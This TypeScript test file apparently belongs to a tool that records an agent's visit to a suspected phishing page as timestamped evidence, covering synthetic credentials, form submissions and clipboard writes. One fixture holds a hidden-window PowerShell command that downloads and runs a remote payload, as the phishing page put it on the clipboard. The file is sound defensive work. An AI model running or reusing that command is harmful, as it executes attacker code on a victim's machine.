import { describe, expect, test } from "bun:test";

import { buildVisitEvidence, type VisitEvidenceFacts } from "./visit";
import { visitBrowserLabel } from "../website/analysis/evidence";
import { sha256Hex } from "../util/hash";

const values = { marker: "ps-7f3a", email: "ps-7f3a@mail.example", password: "Pw-7f3a-x", phone: "+15550107", cardNumber: "4111111111111111", oneTimeCode: "730215" };

const facts: VisitEvidenceFacts = {
	caseId: "380153057440174080",
	route: 0,
	submittedUrl: "https://policy-trust-assurance.onrender.com/help",
	startedAt: new Date("2026-11-15T00:32:40.000Z"),
	endedAt: new Date("2026-11-15T00:34:10.000Z"),
	environment: { device: "Google Chrome on Windows", egress: "Browser Fabric egress policy egress_tor@1", agent: "Browser Fabric task agent", agentOutcome: "completed" },
	syntheticValues: values,
	actions: [
		{ id: "2.1", kind: "type", text: `typed into e3 its value is now ${JSON.stringify(values.email)}`, actor: "agent", selector: "e3", value: values.email, at: "2026-11-15T00:32:51.100Z" },
		// A secret as the visit keeps it: the value the browser typed, with the placeholder the agent typed it as.
		{ id: "2.2", kind: "type", text: `typed into e4 its value is now ${JSON.stringify(values.password)}`, actor: "agent", selector: "e4", value: values.password, typedAs: "{{secret:password}}", at: "2026-11-15T00:32:53.400Z" },
		{ id: "3.1", kind: "click", text: 'clicked e5 "Weitermachen"', actor: "agent", selector: "e5", at: "2026-11-15T00:32:54.000Z" },
		// A person who took the browser over typed this themselves: the record says so.
		{ id: "p2", kind: "type", text: 'Typed into input#otp[name=otp] "Code"', actor: "human", selector: 'input#otp[name=otp] "Code"', value: "481516", at: "2026-11-15T00:32:58.000Z" },
	],
	pages: [{ url: "https://policy-trust-assurance.onrender.com/help", shownFrom: new Date("2026-11-15T00:32:40.000Z") }],
	requests: [
		{ timestamp: "2026-11-15T00:32:41.000Z", url: "https://policy-trust-assurance.onrender.com/_next/static/chunks/a.js", method: "GET", resourceType: "Script" },
		{
			timestamp: "2026-11-15T00:32:54.200Z",
			url: "https://policy-trust-assurance.onrender.com/api/send",
			method: "POST",
			postData: JSON.stringify({ email: values.email, password: values.password }),
			documentUrl: "https://policy-trust-assurance.onrender.com/help",
			requestHeaders: { "content-type": "application/json" },
			response: { status: 200, receivedAt: "2026-11-15T00:32:54.480Z" },
		},
	],
	backends: [],
	clipboardWrites: [{ text: "powershell -w h -c \"iex(irm https://payload.example/a)\"", documentUrl: "https://policy-trust-assurance.onrender.com/help", via: "writeText", at: "2026-11-15T00:32:54.100Z" }],
};

describe("the visit as evidence", () => {
	test("keeps every request with what it carried, the values and the actions, and names the files by hash in a timestamped manifest", async () => {
		const stamped: Buffer[] = [];
		const evidence = await buildVisitEvidence(facts, {
			timestamp: async (content) => {
				stamped.push(content);
				return { authority: "Test TSA", authorityUrl: "http://tsa.test", time: "2026-11-15T00:34:11Z", serialNumber: "7", token: Buffer.from("token") };
			},
		});
		expect(evidence.files.map((file) => file.name)).toEqual(["visit-record.json", "visit-protocol.txt", "visit-manifest.json", "visit-manifest.tsr"]);
		const [record, protocol, manifest, token] = evidence.files;
		// The token covers exactly the manifest, and the manifest exactly the two files.
		expect(stamped).toEqual([manifest!.bytes]);
		expect(token!.bytes.toString()).toBe("token");
		expect(JSON.parse(manifest!.bytes.toString())).toMatchObject({
			caseId: facts.caseId,
			files: [
				{ name: "visit-record.json", sha256: sha256Hex(record!.bytes), size: record!.bytes.byteLength },
				{ name: "visit-protocol.txt", sha256: sha256Hex(protocol!.bytes), size: protocol!.bytes.byteLength },
			],
		});

		const parsed = JSON.parse(record!.bytes.toString());
		expect(parsed.syntheticValues).toEqual(values);
		expect(parsed.actions[0]).toEqual(facts.actions[0]);
		expect(parsed.actions[1]).toMatchObject({ value: values.password, typedAs: "{{secret:password}}" });
		expect(parsed.requests.map((request: { method: string; carries: string[] }) => [request.method, request.carries])).toEqual([["GET", []], ["POST", ["email", "password"]]]);
		expect(parsed.requests[1]).toMatchObject({ postData: facts.requests[1]!.postData, response: { status: 200 } });

		const text = protocol!.bytes.toString();
		expect(text).toContain("They were generated for this visit only and belong to no person");
		expect(text).toContain(`  email address: ${values.email}`);
		// The chronology reads in time order: typing, clicking, then the request that carried both values.
		expect(text).toContain("Visiting agent: Browser Fabric task agent, outcome completed");
		const typedEmail = text.indexOf(`value ${JSON.stringify(values.email)} [element e3]`);
		expect(text).toContain(`Agent type: typed into e4 its value is now ${JSON.stringify(values.password)} value ${JSON.stringify(values.password)} (typed as {{secret:password}}) [element e4]`);
		expect(text).toContain('Person (took over the browser) type: Typed into input#otp[name=otp] "Code" value "481516" [element input#otp[name=otp] "Code"]');
		const clicked = text.indexOf('Agent click: clicked e5 "Weitermachen"');
		const sent = text.indexOf("Request POST https://policy-trust-assurance.onrender.com/api/send carried the synthetic email address, password, sent from https://policy-trust-assurance.onrender.com/help. Answer: HTTP 200 at 2026-11-15 00:32:54.480 UTC.");
		expect(typedEmail).toBeGreaterThan(0);
		expect(clicked).toBeGreaterThan(typedEmail);
		expect(sent).toBeGreaterThan(clicked);
		// What the page put on the clipboard is part of the chronology and the record.
		const copied = text.indexOf(`Page https://policy-trust-assurance.onrender.com/help put on the clipboard (writeText): ${JSON.stringify(facts.clipboardWrites[0]!.text)}`);
		expect(copied).toBeGreaterThan(clicked);
		expect(sent).toBeGreaterThan(copied);
		expect(parsed.clipboardWrites).toEqual(facts.clipboardWrites);
		expect(text).toContain("Requests that carried a synthetic value: 1. Every other request the browser sent during the visit (1)");
		expect(text).toContain(`SHA-256 of visit-record.json: ${sha256Hex(record!.bytes)}`);
	});

	test("without a reachable timestamp authority the record is still kept, without a token", async () => {
		const evidence = await buildVisitEvidence({ ...facts, requests: [], actions: [] }, { timestamp: async () => undefined });
		expect(evidence.files.map((file) => file.name)).toEqual(["visit-record.json", "visit-protocol.txt", "visit-manifest.json"]);
		expect(evidence.timestamp).toBeUndefined();
		expect(evidence.files[1]!.bytes.toString()).toContain("Requests that carried a synthetic value: 0.");
	});

	test("the same visit gives the same record bytes, so its hash can be reproduced", async () => {
		const none = { timestamp: async () => undefined };
		const [first, second] = await Promise.all([buildVisitEvidence(facts, none), buildVisitEvidence(facts, none)]);
		expect(sha256Hex(first.files[0]!.bytes)).toBe(sha256Hex(second.files[0]!.bytes));
	});

	test("records the actual browser OS and User-Agent when the visit presented the reporter's browser", async () => {
		const macUa = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36";
		expect(visitBrowserLabel(undefined, macUa)).toBe("Google Chrome on macOS");
		expect(visitBrowserLabel("iphone", macUa)).toBe("Safari on an iPhone (iOS 18.6.2)");
		expect(visitBrowserLabel(undefined, undefined)).toBe("Google Chrome on Windows");
		expect(visitBrowserLabel(undefined, "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36 Edg/141.0.0.0")).toBe("Microsoft Edge on Windows");
		expect(visitBrowserLabel(undefined, "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Mobile Safari/537.36")).toBe("Google Chrome on Android");

		const evidence = await buildVisitEvidence({
			...facts,
			environment: { ...facts.environment, device: visitBrowserLabel(undefined, macUa), userAgent: macUa },
		}, { timestamp: async () => undefined });
		const parsed = JSON.parse(evidence.files[0]!.bytes.toString());
		expect(parsed.environment).toMatchObject({ device: "Google Chrome on macOS", userAgent: macUa });
		expect(evidence.files[1]!.bytes.toString()).toContain(`Browser: Google Chrome on macOS (User-Agent ${JSON.stringify(macUa)}); network exit: Browser Fabric egress policy egress_tor@1`);
	});
});
